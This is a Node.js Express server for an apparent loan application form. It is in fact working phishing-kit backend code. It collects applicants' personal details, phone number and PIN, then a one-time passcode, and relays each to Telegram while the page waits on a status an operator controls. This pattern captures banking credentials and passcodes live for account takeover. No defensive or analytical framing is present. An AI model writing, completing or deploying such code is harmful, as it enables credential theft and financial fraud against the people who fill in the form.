// server.js
require('dotenv').config();
const express = require('express');
const { v4: uuidv4 } = require('uuid');
const path = require('path');
const { sessions } = require('./db');
const { sendApplicationToTelegram, sendOtpToTelegram } = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// 1. User submits ALL Data + PIN
app.post('/api/submit-pin', async (req, res) => {
    try {
        // Capture all the new form fields
        const { amount, term, phone, pin, email, firstName, lastName, loanType, purpose, employmentStatus, annualIncome } = req.body;
        const sessionId = uuidv4();

        // Save to DB
        sessions.set(sessionId, {
            amount, term, phone, pin, email, firstName, lastName, loanType, purpose, employmentStatus, annualIncome,
            status: 'PENDING_APPROVAL',
            createdAt: Date.now()
        });

        // Set a 5-minute timeout
        setTimeout(() => {
            const session = sessions.get(sessionId);
            if (session && session.status === 'PENDING_APPROVAL') {
                session.status = 'EXPIRED';
                console.log(`Session ${sessionId} expired due to 5-minute timeout.`);
            }
        }, 5 * 60 * 1000);

        // Send to Telegram
        await sendApplicationToTelegram(sessionId, sessions.get(sessionId));

        res.json({ success: true, sessionId });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false, error: "Failed to send to Telegram" });
    }
});

// 2. User submits OTP
app.post('/api/submit-otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = sessions.get(sessionId);

        if (!session) {
            return res.status(404).json({ success: false, error: 'Session not found' });
        }

        session.otp = otp;
        session.status = 'PENDING_OTP_VERIFICATION';

        // Send to Telegram
        await sendOtpToTelegram(sessionId, otp);

        res.json({ success: true });
    } catch (error) {
        console.error("TELEGRAM OTP ERROR:", error.message);
        res.status(500).json({ success: false, error: "Failed to send OTP to Telegram" });
    }
});

// 3. Frontend polls this to check status
app.get('/api/status/:sessionId', (req, res) => {
    const session = sessions.get(req.params.sessionId);
    
    if (!session) {
        return res.status(404).json({ success: false, error: 'Session not found' });
    }

    res.json({ success: true, status: session.status });
});

// Start the server
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});